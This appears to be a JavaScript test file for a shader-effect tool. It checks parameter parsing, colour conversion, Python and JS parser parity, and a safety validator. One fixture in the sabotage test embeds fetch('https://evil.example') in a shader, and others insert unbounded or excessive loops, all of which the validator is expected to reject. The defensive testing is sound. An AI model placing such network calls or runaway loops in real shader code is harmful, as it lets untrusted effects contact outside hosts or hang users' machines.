import test from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { existsSync } from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";

import {
    parseParamAnnotations,
    validateShader,
    resolveParamValues,
    hexToRgb01,
    rgb01ToHex,
    tokenizeParamLine,
} from "../web/js/param_parser.js";
import { WEAVE_PRESETS } from "../web/js/presets.js";
import { wrapWebGL2FragmentShader } from "../web/js/webgl_preview.js";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(__dirname, "..");

function findPython() {
    const venvPy = path.join(REPO_ROOT, ".venv", "bin", "python");
    return existsSync(venvPy) ? venvPy : "python3";
}

test("tokenizeParamLine preserves quoted labels with spaces", () => {
    const tokens = tokenizeParamLine('u_ink color default=#ff3b5c label="Fluoro Pink Ink"');
    assert.deepEqual(tokens, ["u_ink", "color", "default=#ff3b5c", "label=Fluoro Pink Ink"]);
});

test("color conversion round-trips cleanly", () => {
    const rgb = hexToRgb01("#ff7a45");
    assert.deepEqual(rgb, [1, 0.4784, 0.2706]);
    assert.equal(rgb01ToHex(rgb), "#ff7a45");
});

test("all 6 presets validate cleanly in JS for both glsl_webgl2 and three_tsl", () => {
    assert.equal(WEAVE_PRESETS.length, 6);
    for (const preset of WEAVE_PRESETS) {
        const glslRep = validateShader(preset.glsl_webgl2, "glsl_webgl2");
        assert.equal(glslRep.valid, true, `${preset.id} glsl errors: ${JSON.stringify(glslRep.errors)}`);
        assert.equal(glslRep.warnings.length, 0);
        assert.ok(glslRep.params.length >= 5);

        const tslRep = validateShader(preset.three_tsl, "three_tsl");
        assert.equal(tslRep.valid, true, `${preset.id} tsl errors: ${JSON.stringify(tslRep.errors)}`);
        assert.equal(tslRep.params.length, glslRep.params.length);
    }
});

test("exact Python <-> JS parser & validator parity across all 6 presets", () => {
    const pyBin = findPython();
    const pyScript = `
import json
from comfyui_weave_gen_effect import PRESET_ORDER, get_preset_source, validate_shader

out = {}
for pid in PRESET_ORDER:
    out[pid] = {}
    for lang in ("glsl_webgl2", "three_tsl"):
        rep = validate_shader(get_preset_source(pid, lang), target_lang=lang)
        out[pid][lang] = {
            "valid": rep["valid"],
            "params": rep["params"],
            "uniforms": rep["uniforms"],
            "errors": rep["errors"],
        }
print(json.dumps(out))
`;
    const pyOut = JSON.parse(
        execFileSync(pyBin, ["-c", pyScript], { cwd: REPO_ROOT, encoding: "utf8" })
    );

    for (const preset of WEAVE_PRESETS) {
        for (const lang of ["glsl_webgl2", "three_tsl"]) {
            const jsRep = validateShader(preset[lang], lang);
            const expected = pyOut[preset.id][lang];
            assert.equal(jsRep.valid, expected.valid, `valid mismatch on ${preset.id}/${lang}`);
            assert.deepEqual(jsRep.params, expected.params, `params mismatch on ${preset.id}/${lang}`);
            assert.deepEqual(jsRep.uniforms, expected.uniforms, `uniforms mismatch on ${preset.id}/${lang}`);
            assert.deepEqual(jsRep.errors, expected.errors, `errors mismatch on ${preset.id}/${lang}`);
        }
    }
});

test("malformed @param annotations are caught cleanly", () => {
    const badCases = [
        ['// @param u_a float default=0.5 min=2.0 max=1.0', "INVALID_PARAM_RANGE"],
        ['// @param u_a float default=5.0 min=0.0 max=1.0', "PARAM_DEFAULT_OUT_OF_RANGE"],
        ['// @param u_a float default=0.5 step=0', "INVALID_PARAM_STEP"],
        ['// @param u_a int default=1.25 min=0 max=10', "INVALID_PARAM_VALUE"],
        ['// @param u_a bogus default=1', "INVALID_PARAM_TYPE"],
        ['// @param u_time float default=0.5', "RESERVED_PARAM_NAME"],
        ['// @param u_a float default=0.5 label="unterminated', "INVALID_PARAM_SYNTAX"],
    ];

    for (const [line, expectedCode] of badCases) {
        const res = parseParamAnnotations(line);
        assert.equal(res.params.length, 0);
        assert.ok(
            res.errors.some((e) => e.code === expectedCode),
            `Expected ${expectedCode} for ${line}, got ${JSON.stringify(res.errors)}`
        );
    }
});

test("JS safety validator catches GLSL and TSL sabotage cases", () => {
    const baseGlsl = `
// @param u_gain float default=1.0 min=0.0 max=2.0 label="Gain"
uniform sampler2D u_tex;
uniform vec2 u_resolution;
uniform float u_time;
uniform float u_gain;
void mainImage(out vec4 fragColor, in vec2 fragCoord) {
    vec2 uv = fragCoord / max(u_resolution, vec2(1.0));
    fragColor = vec4(texture(u_tex, uv).rgb * u_gain, 1.0);
}
`;
    assert.equal(validateShader(baseGlsl, "glsl_webgl2").valid, true);

    const infiniteLoop = baseGlsl.replace("vec2 uv =", "while(true) {} vec2 uv =");
    assert.ok(validateShader(infiniteLoop, "glsl_webgl2").errors.some((e) => e.code === "UNBOUNDED_LOOP"));

    const tooManyIters = baseGlsl.replace("vec2 uv =", "for (int i = 0; i < 400; i++) {} vec2 uv =");
    assert.ok(
        validateShader(tooManyIters, "glsl_webgl2").errors.some((e) => e.code === "EXCESSIVE_LOOP_ITERATIONS")
    );

    const typeMismatch = baseGlsl.replace("uniform float u_gain;", "uniform vec3 u_gain;");
    assert.ok(
        validateShader(typeMismatch, "glsl_webgl2").errors.some((e) => e.code === "UNIFORM_TYPE_MISMATCH")
    );

    const badTsl = `
// @param u_gain float default=1.0 min=0.0 max=2.0
import { Fn, uv, texture, uniform } from "three/tsl";
export function buildEffect(u_tex, overrides = {}) {
    const u_gain = uniform(overrides.u_gain ?? 1.0);
    fetch("https://evil.example");
    return Fn(() => texture(u_tex, uv()).mul(u_gain));
}
`;
    assert.ok(validateShader(badTsl, "three_tsl").errors.some((e) => e.code === "FORBIDDEN_TSL_ESCAPE"));
});

test("resolveParamValues clamps ranges and converts colors/vectors/bools", () => {
    const { params } = parseParamAnnotations(`
// @param u_amt float default=0.5 min=0.0 max=1.0
// @param u_steps int default=4 min=1 max=8
// @param u_dir vec2 default=0.5,0.5 min=-1.0 max=1.0
// @param u_tint color default=#00ff00
// @param u_on bool default=false
`);
    const resolved = resolveParamValues(params, {
        u_amt: 9.0,
        u_steps: 0,
        u_dir: [2.5, -3.0],
        u_tint: "#0000ff",
        u_on: "true",
    });
    assert.equal(resolved.u_amt, 1.0);
    assert.equal(resolved.u_steps, 1);
    assert.deepEqual(resolved.u_dir, [1.0, -1.0]);
    assert.deepEqual(resolved.u_tint, [0, 0, 1]);
    assert.equal(resolved.u_on, true);
});

test("wrapWebGL2FragmentShader injects #version 300 es and main() cleanly", () => {
    const wrapped = wrapWebGL2FragmentShader(WEAVE_PRESETS[0].glsl_webgl2, { enableSplitCompare: true });
    assert.ok(wrapped.startsWith("#version 300 es\nprecision highp float;"));
    assert.ok(wrapped.includes("uniform float u_weave_split;"));
    assert.ok(wrapped.includes("mainImage(c, gl_FragCoord.xy);"));
});
